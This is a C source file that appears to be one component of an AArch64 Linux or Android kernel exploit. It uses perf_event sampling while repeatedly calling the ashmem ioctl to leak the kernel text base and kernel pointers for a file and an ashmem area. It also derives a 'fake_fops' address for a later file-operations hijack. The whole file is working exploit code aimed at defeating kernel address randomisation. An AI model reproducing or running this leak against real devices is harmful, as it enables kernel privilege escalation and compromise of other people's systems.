#define _GNU_SOURCE
#include "perf_leak.h"
#include "target.h"

#include <errno.h>
#include <linux/ioctl.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define ASHMEM_GET_SIZE _IO(TAS305_ASHMEM_IOC_TYPE, 4)
#define PERF_DATA_PAGES 128U
#define MAX_ROWS 32768U
#define COUNT_SLOTS 16384U

struct perf_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *data;
    size_t data_size;
    size_t map_size;
};

struct sample_row {
    uint64_t ip;
    uint64_t x0;
    uint64_t x19;
    uint64_t pc;
};

struct count_slot {
    uint64_t value;
    unsigned count;
};

static struct sample_row rows[MAX_ROWS];
static struct count_slot base_counts[COUNT_SLOTS];

struct binding_slot {
    uint64_t file;
    uint64_t area;
    unsigned count;
};

static struct binding_slot binding_counts[COUNT_SLOTS];

static void ring_copy(void *dst, const struct perf_ring *ring, uint64_t at,
                      size_t length) {
    size_t first = ring->data_size - (size_t)(at % ring->data_size);
    if (first > length) first = length;
    memcpy(dst, ring->data + at % ring->data_size, first);
    if (first < length)
        memcpy((unsigned char *)dst + first, ring->data, length - first);
}

static size_t count_hash(uint64_t value) {
    value ^= value >> 33;
    value *= 0xff51afd7ed558ccdULL;
    value ^= value >> 33;
    return (size_t)value & (COUNT_SLOTS - 1U);
}

static int count_add(struct count_slot *table, uint64_t value) {
    if (!value) return 0;
    size_t slot = count_hash(value);
    for (size_t probe = 0; probe < COUNT_SLOTS; probe++) {
        struct count_slot *item = &table[(slot + probe) & (COUNT_SLOTS - 1U)];
        if (!item->value) {
            item->value = value;
            item->count = 1;
            return 1;
        }
        if (item->value == value) {
            item->count++;
            return 1;
        }
    }
    return 0;
}

static struct count_slot count_best(const struct count_slot *table) {
    struct count_slot best = {0};
    for (size_t i = 0; i < COUNT_SLOTS; i++)
        if (table[i].count > best.count) best = table[i];
    return best;
}

static int binding_add(uint64_t file, uint64_t area) {
    if (!file || !area) return 0;
    size_t slot = count_hash(file ^ (area << 1) ^ (area >> 31));
    for (size_t probe = 0; probe < COUNT_SLOTS; probe++) {
        struct binding_slot *item =
            &binding_counts[(slot + probe) & (COUNT_SLOTS - 1U)];
        if (!item->file) {
            item->file = file;
            item->area = area;
            item->count = 1;
            return 1;
        }
        if (item->file == file && item->area == area) {
            item->count++;
            return 1;
        }
    }
    return 0;
}

static struct binding_slot binding_best(void) {
    struct binding_slot best = {0};
    for (size_t i = 0; i < COUNT_SLOTS; i++)
        if (binding_counts[i].count > best.count) best = binding_counts[i];
    return best;
}

static int kernel_pc(uint64_t value) {
    return value >= 0xffff000000000000ULL && value < PERF_CONTEXT_MAX &&
           !(value & 3U);
}

static void add_text_candidates(uint64_t pc) {
    if (!kernel_pc(pc)) return;
    const uint64_t begin = OFF_ASHMEM_IOCTL;
    const uint64_t end = OFF_ASHMEM_IOCTL + SIZE_ASHMEM_IOCTL;
    const uint64_t residue = pc & 0xfffULL;
    for (uint64_t page = begin & ~0xfffULL; page <= (end - 1) &&
         page <= UINT64_MAX - 0x1000ULL; page += 0x1000ULL) {
        uint64_t offset = page | residue;
        if (offset < begin || offset >= end || pc < offset) continue;
        uint64_t base = pc - offset;
        if (!(base & 0xfffULL) && kernel_pc(base) &&
            (base & 0x1fffffULL) == 0x80000ULL)
            (void)count_add(base_counts, base);
    }
}

static int in_binding_window(uint64_t pc, uint64_t base) {
    return kernel_pc(pc) && pc >= base + OFF_ASHMEM_IOCTL_BIND_LO &&
           pc < base + OFF_ASHMEM_IOCTL_BIND_HI;
}

static int paired_binding_pc(uint64_t ip, uint64_t pc, uint64_t base) {
    if (!in_binding_window(ip, base) || !in_binding_window(pc, base))
        return 0;
    uint64_t distance = ip > pc ? ip - pc : pc - ip;
    return distance <= 16U;
}

static void close_perf(struct perf_ring *ring);

static int start_perf(struct perf_ring *ring) {
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = PERF_ATTR_SIZE_VER4;
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 50000;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    attr.sample_regs_intr = (1ULL << 0) | (1ULL << 19) | (1ULL << 32);
    attr.disabled = 1;
    attr.exclude_hv = 1;
    attr.wakeup_events = 1;
    ring->fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1,
                            PERF_FLAG_FD_CLOEXEC);
    if (ring->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page <= 0 || page > 65536) {
        close_perf(ring);
        errno = EINVAL;
        return -1;
    }
    ring->map_size = (size_t)page * (PERF_DATA_PAGES + 1U);
    void *map = mmap(NULL, ring->map_size, PROT_READ | PROT_WRITE, MAP_SHARED,
                     ring->fd, 0);
    if (map == MAP_FAILED) {
        close_perf(ring);
        return -1;
    }
    ring->meta = map;
    ring->data = (const unsigned char *)map + page;
    ring->data_size = (size_t)page * PERF_DATA_PAGES;
    if (!!ring->meta->data_offset != !!ring->meta->data_size) {
        close_perf(ring);
        errno = EINVAL;
        return -1;
    }
    if (ring->meta->data_offset && ring->meta->data_size) {
        if (ring->meta->data_offset >= ring->map_size ||
            ring->meta->data_size > ring->map_size - ring->meta->data_offset) {
            close_perf(ring);
            errno = EINVAL;
            return -1;
        }
        ring->data = (const unsigned char *)map + ring->meta->data_offset;
        ring->data_size = ring->meta->data_size;
    }
    if (ioctl(ring->fd, PERF_EVENT_IOC_RESET, 0) ||
        ioctl(ring->fd, PERF_EVENT_IOC_ENABLE, 0)) {
        close_perf(ring);
        return -1;
    }
    return 0;
}

static void stop_perf(struct perf_ring *ring) {
    if (ring->fd >= 0) (void)ioctl(ring->fd, PERF_EVENT_IOC_DISABLE, 0);
}

static void close_perf(struct perf_ring *ring) {
    if (ring->meta && ring->meta != MAP_FAILED)
        (void)munmap(ring->meta, ring->map_size);
    if (ring->fd >= 0) (void)close(ring->fd);
    memset(ring, 0, sizeof(*ring));
    ring->fd = -1;
}

static unsigned drain_perf(struct perf_ring *ring, unsigned *lost,
                           unsigned *malformed) {
    uint64_t head = __atomic_load_n(&ring->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = ring->meta->data_tail;
    unsigned used = 0;
    if (head - tail > ring->data_size) {
        tail = head - ring->data_size;
        (*lost)++;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        ring_copy(&h, ring, tail, sizeof(h));
        if (h.size < sizeof(h) || h.size > ring->data_size ||
            h.size > head - tail) {
            (*malformed)++;
            break;
        }
        if (h.type == PERF_RECORD_LOST) {
            (*lost)++;
        } else if (h.type == PERF_RECORD_SAMPLE &&
                   (h.misc & PERF_RECORD_MISC_CPUMODE_MASK) ==
                       PERF_RECORD_MISC_KERNEL) {
            uint64_t pos = tail + sizeof(h), end = tail + h.size;
            uint64_t ip = 0, abi = 0, x0 = 0, x19 = 0, pc = 0;
            if (pos + 40 != end) {
                (*malformed)++;
            } else {
                ring_copy(&ip, ring, pos, 8); pos += 8;
                ring_copy(&abi, ring, pos, 8); pos += 8;
                ring_copy(&x0, ring, pos, 8); pos += 8;
                ring_copy(&x19, ring, pos, 8); pos += 8;
                ring_copy(&pc, ring, pos, 8);
                if (abi == PERF_SAMPLE_REGS_ABI_64 && used < MAX_ROWS)
                    rows[used++] = (struct sample_row){ip, x0, x19, pc};
                else if (abi == PERF_SAMPLE_REGS_ABI_64)
                    (*malformed)++;
                else if (abi != PERF_SAMPLE_REGS_ABI_64)
                    (*malformed)++;
            }
        }
        tail += h.size;
    }
    __atomic_store_n(&ring->meta->data_tail, tail, __ATOMIC_RELEASE);
    return used;
}

int leak_ashmem_area_and_text(int ashmem_fd, struct ashmem_perf_leak *out) {
    if (ashmem_fd < 0 || !out) return -1;
    memset(out, 0, sizeof(*out));
    memset(rows, 0, sizeof(rows));
    memset(base_counts, 0, sizeof(base_counts));
    memset(binding_counts, 0, sizeof(binding_counts));

    struct perf_ring ring;
    if (start_perf(&ring)) {
        close_perf(&ring);
        return -1;
    }
    struct timespec start, now;
    if (clock_gettime(CLOCK_MONOTONIC, &start)) {
        close_perf(&ring);
        return -1;
    }
    unsigned calls = 0, errors = 0;
    do {
        errno = 0;
        long size = ioctl(ashmem_fd, ASHMEM_GET_SIZE, 0);
        if (size < 0) errors++;
        calls++;
        if ((calls & 255U) == 0) {
            sched_yield();
            if (clock_gettime(CLOCK_MONOTONIC, &now)) break;
            int64_t elapsed = (int64_t)(now.tv_sec - start.tv_sec) *
                              1000000000LL +
                              (int64_t)now.tv_nsec - start.tv_nsec;
            if (elapsed < 0 || elapsed >= 450000000LL) break;
        }
    } while (calls < 1000000U);
    stop_perf(&ring);
    out->samples = drain_perf(&ring, &out->lost, &out->malformed);
    close_perf(&ring);
    if (errors || out->lost || out->malformed || out->samples < 8) return -1;

    for (unsigned i = 0; i < out->samples; i++) {
        add_text_candidates(rows[i].ip);
        add_text_candidates(rows[i].pc);
    }
    struct count_slot best_base = count_best(base_counts);
    if (best_base.count < 6 || !kernel_pc(best_base.value) ||
        (best_base.value & 0xfffULL) ||
        (best_base.value & 0x1fffffULL) != 0x80000ULL) return -1;

    for (unsigned i = 0; i < out->samples; i++) {
        /* PERF_SAMPLE_REGS_INTR belongs to the sampled interrupt PC.  Do not
         * bind x0/x19 from a record whose IP merely happens to be nearby:
         * both PCs must be in the exact post-load window and agree within
         * four AArch64 instructions. */
        if (!paired_binding_pc(rows[i].ip, rows[i].pc, best_base.value))
            continue;
        out->function_samples++;
        if (tas305_kernel_ptr(rows[i].x0) && !(rows[i].x0 & 7U) &&
            tas305_kernel_ptr(rows[i].x19) && !(rows[i].x19 & 7U))
            (void)binding_add(rows[i].x0, rows[i].x19);
    }
    struct binding_slot best_binding = binding_best();
    if (out->function_samples < 4 || best_binding.count < 4 ||
        !tas305_kernel_ptr(best_binding.file) ||
        !tas305_kernel_ptr(best_binding.area)) return -1;

    out->text_base = best_base.value;
    out->file = best_binding.file;
    out->area = best_binding.area;
    out->fake_fops = best_binding.area + KBASE_FOPS_AREA_OFF;
    out->binding_votes = best_binding.count;
    if (out->file > UINT64_MAX - FILE_FOP_OFF ||
        out->area > UINT64_MAX - KBASE_FOPS_AREA_OFF) return -1;
    printf("PERF_LEAK calls=%u samples=%u function=%u base_votes=%u "
           "binding_votes=%u text=0x%016llx file=0x%016llx "
           "area=0x%016llx fake=0x%016llx\n",
           calls, out->samples, out->function_samples, best_base.count,
           out->binding_votes, (unsigned long long)out->text_base,
           (unsigned long long)out->file,
           (unsigned long long)out->area,
           (unsigned long long)out->fake_fops);
    return 0;
}
